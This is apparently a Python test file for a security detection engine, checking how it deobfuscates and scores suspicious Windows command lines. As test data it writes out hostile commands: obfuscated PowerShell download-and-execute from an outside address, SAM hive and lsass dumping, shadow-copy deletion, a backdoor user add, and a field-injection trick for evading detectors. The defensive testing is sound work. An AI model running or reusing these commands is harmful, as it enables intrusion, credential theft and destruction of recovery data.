"""Round 9 (2026-12-16 review of rounds 6-8): resource limits and four holes.

  1  one short command line can no longer stall or exhaust a fuse: what resolving adds is
     capped (a capped text is unreadable: "runs code it builds at run time", medium, never
     nothing); decoded text is capped per row; the printed-text and paren reads are linear.
  2  a Details field named twice: the first copy is never replaced, the row is not whole,
     its whole text is read, and it is never folded into a routine nor lowered by a rule
     that reads its fields.
  3  the cheap look (_hint) lets through every construct _deobf resolves.
  4  a burst's hour is judged on the whole gap chain: adding an EARLIER detection never
     lowers a later burst.
  5  printed text written to a file that a later command runs is code.
  6  procdump's crash/hang captures of a named process and a slice of a script's lines
     joined with a separator are not attacks.
  7  every test class of a fusion test file sits above its unittest.main() block.

Synthetic hosts, users, paths and addresses only.
"""
import ast
import base64
import glob
import gzip
import os
import random
import sys
import time
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from _engine import lib  # noqa: E402
from services.fusion import weighting as W  # noqa: E402
from services.fusion import mappers as DET  # noqa: E402
from services.fusion.schema import Entity  # noqa: E402

from test_fusion_rules_detections import HAY, PS, hay, fuse, titled  # noqa: E402
import test_fusion_code_mutations as CM  # noqa: E402
import test_fusion_round8_correctness as R8  # noqa: E402

LSASS = [{"Pid": 620, "Ppid": 500, "Name": "lsass.exe", "Exe": r"C:\Windows\System32\lsass.exe",
          "CreateTime": "2026-03-01T08:00:00Z", "_hostname": "WS01", "_client_id": "C.WS01"}]


def ev(cmd, **attrs):
    return Entity(id="x", type="event", label="x", anomaly=0, severity="low", attrs={"ev_cmdline": cmd, **attrs})


def content(cmd, level="medium"):
    fs = fuse({HAY: [hay("Suspicious Command", cmd, level=level)], "Windows.System.Pslist": LSASS})
    return [(f.title, f.severity) for f in fs
            if f.title.startswith(("PowerShell", "Recovery", "Credential", "Process memory"))]


def deobf(cmd):
    """(the text as the shells read it, was it too big to resolve)"""
    return lib._rule_text(cmd)[0]


def expand(cmd):
    """(the text with what its blobs hold, was a blob left unread)"""
    return lib._rule_text(cmd)[1]


def hint(cmd):
    return lib._rule_text(cmd)[5]


def hits(rule, cmd):
    return lib._rule_row(ev(cmd))[rule]


# The engine's limits: what resolving may add to a text, all decoded text of a row, the blobs of a row
MAX_GROWTH, MAX_DECODED, MAX_BLOBS = 128 * 1024, 64 * 1024, 20


def _gz_enc(n):
    """An -EncodedCommand whose script gunzips a blob of n copies of a hive save."""
    payload = " ; ".join([r"reg save HKLM\SAM x 'q'"] * n)
    blob = base64.b64encode(gzip.compress(payload.encode())).decode()
    inner = (f"$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{blob}'));IEX (New-Object "
             "IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]"
             "::Decompress))).ReadToEnd()")
    return "powershell.exe -nop -enc " + base64.b64encode(inner.encode("utf-16le")).decode()


# The review's worst inputs (each took 12 s to 177 s at e64bd1de).
WORST = {
    "set expansion (30 KB)": "cmd.exe /c set a=" + "A" * 15000 + " & echo " + "%a%" * 5000,
    "set replace (28 KB)": "set a=b " + "%a:x=y " * 4000,
    "-f repeat (30 KB)": "iex ('" + "{0}" * 5000 + "' -f '" + "A" * 15000 + "')",
    "printed text (10 KB)": " ; ".join([r"reg save HKLM\SAM x 'q'"] * 400),
    "gzip -enc (973 chars)": _gz_enc(800),
    "nested iex (18 KB)": "iex (" * 3000 + ")" * 3000 + "; $u = 1; iwr u",
    "redirects to 3,000 files": " & ".join([f"echo reg save HKLM\\SAM x > a{i}.txt" for i in range(3000)]),
    "quotes before a pipe": "echo " + " ".join(["'a'"] * 3000) + " > a.txt ; reg save HKLM\\SAM x",
}


# ---------------------------------------------------------------------------- 1
class OneRowCannotStallAFuse(unittest.TestCase):
    def test_each_worst_input_reads_in_under_a_second(self):
        self.assertEqual(len(_gz_enc(800)), 973)
        slow = {}
        for name, cmd in WORST.items():
            e = ev(cmd)
            t0 = time.perf_counter()
            lib._rule_row(e)                               # what every rule reads in the row
            lib._rules_detections_keep([e])
            dt = time.perf_counter() - t0
            if dt >= 1.0:
                slow[name] = round(dt, 2)
        self.assertEqual({}, slow)

    def test_resolving_never_grows_a_text_past_its_budget(self):
        for cmd in WORST.values():
            out, _ = deobf(cmd)
            self.assertLessEqual(len(out), len(cmd) + min(3 * len(cmd) + 8192, MAX_GROWTH))
        self.assertLessEqual(len(expand(_gz_enc(5000))[0]), 4 * MAX_DECODED)

    def test_a_text_too_big_to_resolve_is_code_built_at_run_time_never_nothing(self):
        for name in ("set expansion (30 KB)", "set replace (28 KB)", "-f repeat (30 KB)"):
            self.assertTrue(deobf(WORST[name])[1], name)
            self.assertTrue(hits("runtime_exec", WORST[name]), name)
        rows = content(WORST["-f repeat (30 KB)"], level="informational")
        self.assertEqual([("medium", True)], [(s, t.startswith("PowerShell runs code it builds at run time"))
                                              for t, s in rows])

    def test_what_is_plain_beside_an_inflation_is_still_read(self):
        cmd = "cmd.exe /c set a=" + "A" * 15000 + " & echo " + "%a%" * 5000 + " & reg save HKLM\\SAM C:\\t\\s.hiv"
        self.assertTrue(hits("cred_dump_hits", cmd))

    def test_small_obfuscations_still_resolve(self):
        self.assertIn("vssadmin", deobf("cmd /c %os:Windows_NT=vss%%os:Windows_NT=admin% delete shadows")[0])
        self.assertIn("iex", deobf("& ('{1}{0}' -f 'x','ie')")[0])
        self.assertFalse(deobf("& ('{1}{0}' -f 'x','ie')")[1])

    def test_blobs_left_unread_are_not_nothing(self):
        blobs = ";".join(f"$x{i}=[Convert]::FromBase64String('{base64.b64encode(('w' * 40 + str(i)).encode()).decode()}')"
                         for i in range(MAX_BLOBS + 2))
        self.assertTrue(expand(blobs)[1])


# ---------------------------------------------------------------------------- 2
class AFieldNamedTwice(unittest.TestCase):
    def test_the_first_copy_wins_and_every_copy_is_kept(self):
        pd = DET.parse_details("Cmdline: evil.exe -x # ¦ Cmdline: notepad.exe ¦ Proc: C:\\a.exe ¦ Cmdline: z")
        self.assertEqual("evil.exe -x #", pd["cmdline"])
        self.assertEqual("notepad.exe", pd["cmdline#2"])
        self.assertEqual("z", pd["cmdline#3"])

    def test_a_repeated_field_is_cut_in_any_details(self):
        self.assertTrue(DET.cut_by_delimiter("ScriptBlock: iex $x # ¦ ScriptBlock: Get-Date ¦ Path: C:\\a.ps1"))
        self.assertFalse(DET.cut_by_delimiter("ScriptBlock: Get-Date ¦ Path: C:\\a.ps1"))
        self.assertFalse(DET.cut_by_delimiter("Cmdline: a.exe ¦ Proc: C:\\a.exe ¦ PID: 4"))

    def test_the_content_rules_read_past_an_injected_field(self):
        for level in ("medium", "informational"):
            self.assertTrue(titled(fuse({HAY: [hay("Suspicious Command",
                f"{PS} -c \"iex(iwr http://198.51.100.7/a.ps1) # ¦ Cmdline: C:\\Windows\\System32\\notepad.exe\"",
                level=level)]}), "download-and-execute"), level)
            self.assertTrue(titled(fuse({HAY: [hay("Suspicious Command",
                r"cmd.exe /c vssadmin delete shadows /all /quiet & rem ¦ Cmdline: C:\Windows\System32\notepad.exe",
                level=level)]}), "Recovery-inhibiting"), level)

    def test_a_script_blocks_repeated_field_is_never_a_routine_object(self):
        from _engine import C
        e = Entity(id="e", type="event", label="x",
                   attrs={"details": "ScriptBlock: Invoke-Mimikatz # ¦ ScriptBlock: Get-Date ¦ Path: C:\\a.ps1"})
        self.assertIsNone(C._routine_object(e))

    def test_an_injected_routine_command_is_not_folded_into_the_fleet_routine(self):
        F = CM.FleetRoutine
        bad = "net.exe user backdoor Synth3tic! /add # ¦ Cmdline: " + F.BEN
        rows = F().rows() + [CM.hay(F.T, CM.at(5, 12), CM.ps(bad), h=1, rec=999)]
        g = CM.fuse({HAY: rows}, window=CM.WIN)
        (eid,) = CM.event_ids(g, "backdoor")
        CM.Case.assertShown(self, g, eid)

    def test_an_injected_routine_command_is_not_folded_into_the_hosts_routine(self):
        Ro = CM.RoutineOnHost
        rows = Ro().rows()
        rows[7] = CM.hay(Ro.T, CM.at(8, 16), CM.ps("net.exe user backdoor Synth3tic! /add # ¦ Cmdline: " + Ro.BEN), rec=8)
        g = CM.fuse({HAY: rows}, window=CM.WIN)
        (eid,) = CM.event_ids(g, "backdoor")
        CM.Case.assertShown(self, g, eid)

    def test_an_injected_trusted_proc_never_lowers_the_row(self):
        rule = next(r for r in W.load()["entity_rules"] if r.get("id") == "program-writes-own-settings")
        key = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Features\TamperProtection"
        det = (f"EventType: SetValue ¦ TgtObj: {key} ¦ Details: 0 ¦ Proc: C:\\Program Files\\Windows Defender\\"
               f"MsMpEng.exe ¦ Proc: C:\\Windows\\System32\\reg.exe")
        e = Entity(id="e", type="event", label="x", flags=["sigma"], attrs={
            "title": "Disable Windows Defender Functionalities Via Registry Keys", "details": det,
            "ev_proc": DET.parse_details(det)["proc"]})
        self.assertFalse(W.matches(rule, e))
        whole = det.rsplit(" ¦ ", 1)[0]          # the same row, the field named once: lowered
        e.attrs.update(details=whole, ev_proc=DET.parse_details(whole)["proc"])
        self.assertTrue(W.matches(rule, e))


# ---------------------------------------------------------------------------- 3
GATE_CASES = {
    "delayed expansion, replace": r'cmd.exe /v:on /c "!os:Windows_NT=vss!!os:Windows_NT=admin! delete shadows /all /quiet"',
    "delayed expansion, substring": r'cmd.exe /v:on /c "!programdata:~4,1!!comspec:~-1!!programdata:~6,1! save HKLM\SAM C:\t\s.hiv"',
    "parenthesised joins": f"{PS} -c \"& (('iw')+('r')) http://198.51.100.7/a.ps1 -UseBasicParsing | & (('ie')+('x'))\"",
    "-f with alignment": f"{PS} -c \"& ('{{0,1}}{{1,1}}' -f 'iw','r') http://198.51.100.7/a.ps1 | & ('{{0,1}}{{1,1}}' -f 'ie','x')\"",
    "-f with a format": f"{PS} -c \"& ('{{1:}}{{0:}}' -f 'admin','vss') delete shadows /all /quiet\"",
    "[string]::Join": f"{PS} -c \"& ([string]::Join('',('i','w','r'))) http://198.51.100.7/a.ps1 | & ([string]::Join('',('i','e','x')))\"",
    "-f alignment, vssadmin": f"{PS} -c \"& ('{{1,1}}{{0,1}}' -f 'admin','vss') delete shadows /all /quiet\"",
    "parenthesised join, reg save": f"{PS} -c \"& (('re')+('g')) save HKLM\\SAM C:\\t\\s.hiv\"",
    "picked then joined": f"{PS} -c \"& ('xi'[1]+'ex') (iwr http://198.51.100.7/a.ps1)\"",
}


class TheCheapLookPassesWhatDeobfReads(unittest.TestCase):
    def test_the_reviews_shapes_pass_and_are_found(self):
        for name, cmd in GATE_CASES.items():
            self.assertTrue(hint(cmd), name)
            self.assertTrue(content(cmd, level="informational"), name)

    def test_property_the_look_holds_whenever_it_holds_on_the_resolved_text(self):
        rnd = random.Random(9)
        words = ["iex", "iwr", "vssadmin", "reg", "ntdsutil", "procdump", "comsvcs", "wbadmin", "bcdedit"]

        def ps_piece(w):
            cut = rnd.randrange(1, len(w))
            a, b = w[:cut], w[cut:]
            return rnd.choice([
                f"('{a}'+'{b}')", f"(('{a}')+('{b}'))", f"('{{1}}{{0}}' -f '{b}','{a}')",
                f"('{{1,1}}{{0,1}}' -f '{b}','{a}')", f"('{{1:}}{{0:}}' -f '{b}','{a}')",
                f"([string]::Join('',({','.join(repr(c) for c in w)})))", f"(({','.join(repr(c) for c in w)}) -join '')",
                f"('x{a}'[1..{len(a)}] -join '' + '{b}')", "(" + "+".join(f"[char]{ord(c)}" for c in w) + ")"])

        def cmd_piece(w):
            cut = rnd.randrange(1, len(w))
            a, b = w[:cut], w[cut:]
            mark = rnd.choice("%!")
            return rnd.choice([f"{mark}os:Windows_NT={a}{mark}{b}", f"{a}^{b}", f'{a}"{b}"',
                               f"set x={a}& {mark}x{mark}{b}"])
        missed = []
        for _ in range(400):
            w = rnd.choice(words)
            x = (f"& {ps_piece(w)} save HKLM\\SAM x" if rnd.random() < 0.5
                 else f"cmd /v:on /c {cmd_piece(w)} delete shadows /all")
            if hint(deobf(x)[0]) and not hint(x):
                missed.append(x)
        self.assertEqual([], missed[:5])


# ---------------------------------------------------------------------------- 4
def _r(t, h, m, level="medium", rec=0):
    return R8.hay(t, R8.at(2, h, m), f"Cmdline: {t.replace(' ', '_').lower()}.exe -q", level=level, rec=rec)


RANK = {"low": 1, "medium": 2, "high": 3, "critical": 4}


class AnEarlierDetectionNeverLowersALaterBurst(unittest.TestCase):
    BASE = ([_r("Rule F", 8, 0, rec=1), _r("Rule X", 9, 20, rec=2), _r("High H", 10, 30, "high", rec=3)]
            + [_r(f"Rule M{i}", 10, 45 + i * 4, rec=10 + i) for i in range(5)])

    def test_the_reviews_example(self):
        self.assertEqual(["high"], R8.bursts(R8.fuse({R8.HAY: self.BASE}, window=R8.WIN)))
        for level in ("high", "medium"):
            got = R8.bursts(R8.fuse({R8.HAY: self.BASE + [_r("Rule S", 6, 40, level, rec=50)]}, window=R8.WIN))
            self.assertIn("high", got, level)

    def test_mediums_alone_stay_medium_across_the_cut(self):
        rows = [r for r in self.BASE if r["Level"] == "medium"] + [_r("Rule S", 6, 40, rec=50)]
        self.assertNotIn("high", R8.bursts(R8.fuse({R8.HAY: rows}, window=R8.WIN)))

    def test_property_adding_an_earlier_detection_never_lowers_a_burst(self):
        rnd = random.Random(19)
        for trial in range(40):
            n_med, n_high = rnd.randint(5, 8), rnd.randint(1, 2)
            rows = [R8.hay(f"Rule {trial}-{i}", R8.at(2, 9, rnd.randrange(0, 330)), f"Cmdline: t{i}.exe -q",
                           level="medium" if i < n_med else "high", rec=1000 + i) for i in range(n_med + n_high)]
            first = min(r["Timestamp"] for r in rows)
            m0 = int(first[11:13]) * 60 + int(first[14:16]) - 9 * 60
            extra = R8.hay(f"Earlier {trial}", R8.at(2, 9, max(0, m0 - rnd.randrange(1, 110))), "Cmdline: early.exe -q",
                           level=rnd.choice(["medium", "high"]), rec=5000)
            before = max((RANK[s] for s in R8.bursts(R8.fuse({R8.HAY: rows}, window=R8.WIN))), default=0)
            after = max((RANK[s] for s in R8.bursts(R8.fuse({R8.HAY: rows + [extra]}, window=R8.WIN))), default=0)
            self.assertGreaterEqual(after, before, (trial, [(r["Title"], r["Timestamp"], r["Level"]) for r in rows],
                                                    extra["Timestamp"]))


# ---------------------------------------------------------------------------- 5
class PrintedThenRun(unittest.TestCase):
    def test_printed_to_a_file_a_later_command_runs_is_code(self):
        for cmd, what in (
                (r"cmd.exe /c echo reg save HKLM\SAM C:\t\s.hiv > C:\t\a.txt & cmd.exe < C:\t\a.txt", "Credential"),
                (r"cmd.exe /c echo vssadmin delete shadows /all /quiet > C:\t\a.txt & ren C:\t\a.txt a.cmd & C:\t\a.cmd",
                 "Recovery"),
                (f"{PS} -c \"Write-Output 'reg save HKLM\\SAM C:\\t\\s.hiv' > C:\\t\\a.txt; "
                 f"Get-Content C:\\t\\a.txt | cmd\"", "Credential"),
                (r"cmd.exe /c echo vssadmin delete shadows /all /quiet > C:\t\a.txt & copy C:\t\a.txt C:\t\a.bat"
                 r" & call C:\t\a.bat", "Recovery"),
                (f"{PS} -c \"Write-Output 'vssadmin delete shadows /all /quiet' > a.txt; powershell -File a.txt\"",
                 "Recovery")):
            got = content(cmd, level="informational")
            self.assertTrue([t for t, s in got if t.startswith(what) and s == "high"], (cmd, got))

    def test_printed_to_a_file_that_is_only_read_stays_text(self):
        for cmd in (r"cmd /c echo reg save HKLM\SAM x > C:\t\howto.txt & type C:\t\howto.txt",
                    r"cmd /c echo vssadmin delete shadows /all > notes.txt & notepad notes.txt",
                    r"cmd.exe /c echo reg save HKLM\SAM C:\t\s.hiv > howto.txt"):
            self.assertEqual([], content(cmd), cmd)


# ---------------------------------------------------------------------------- 6
class BenignAdminShapes(unittest.TestCase):
    def test_procdump_crash_and_hang_captures_of_a_named_process(self):
        for cmd in (r"C:\Tools\procdump64.exe -accepteula -ma -e 1 -w w3wp.exe C:\dumps",
                    r"C:\Tools\procdump.exe -ma -n 3 -s 5 w3wp.exe C:\dumps",
                    r"C:\Tools\procdump.exe -ma -c 80 -m 500 w3wp.exe C:\dumps"):
            self.assertEqual([], content(cmd, level="informational"), cmd)

    def test_procdump_of_lsass_or_an_unknown_pid_is_still_found(self):
        self.assertEqual([("high", True)], [(s, "Credential" in t) for t, s in
                                            content(r"procdump.exe -accepteula -ma lsass.exe C:\t\l.dmp")])
        self.assertEqual([("medium", True)], [(s, "Process memory" in t) for t, s in
                                              content(r"procdump.exe -accepteula -ma 4312 C:\t\a.dmp")])
        self.assertEqual([("high", True)], [(s, "Credential" in t) for t, s in
                                            content(r"procdump.exe -accepteula -ma -e 1 620 C:\t\a.dmp")])

    def test_a_slice_of_a_scripts_lines_joined_with_a_separator_is_not_built_at_run_time(self):
        for cmd in (f"{PS} -c \"$c = Get-Content C:\\Scripts\\setup.ps1; iex ($c[0..20] -join [Environment]::NewLine)\"",
                    f"{PS} -c \"$l = Get-Content C:\\Scripts\\x.ps1; & ([scriptblock]::Create($l[1..($l.Count-1)] -join [char]10))\""):
            self.assertIsNone(hits("runtime_exec", cmd), cmd)
            self.assertEqual([], content(cmd, level="informational"), cmd)

    def test_characters_picked_and_joined_with_nothing_are_still_built_at_run_time(self):
        for cmd in ("$s = $args[0]; iex ($s[5,3,1] -join '')",
                    "$s = $args[0]; & ([string]::Join('', $s[2,1,0])) http://198.51.100.7/a"):
            self.assertTrue(hits("runtime_exec", cmd), cmd)


# ---------------------------------------------------------------------------- 7
class EveryTestClassRuns(unittest.TestCase):
    def test_no_test_class_sits_below_the_main_block(self):
        late = []
        for path in sorted(glob.glob(os.path.join(_HERE, "test_fusion_*.py"))):
            body = ast.parse(open(path, encoding="utf-8").read()).body
            main = next((i for i, n in enumerate(body) if isinstance(n, ast.If)
                         and "__main__" in ast.unparse(n.test)), None)
            if main is not None:
                late += [f"{os.path.basename(path)}:{n.name}" for n in body[main + 1:] if isinstance(n, ast.ClassDef)]
        self.assertEqual([], late)


if __name__ == "__main__":
    unittest.main()
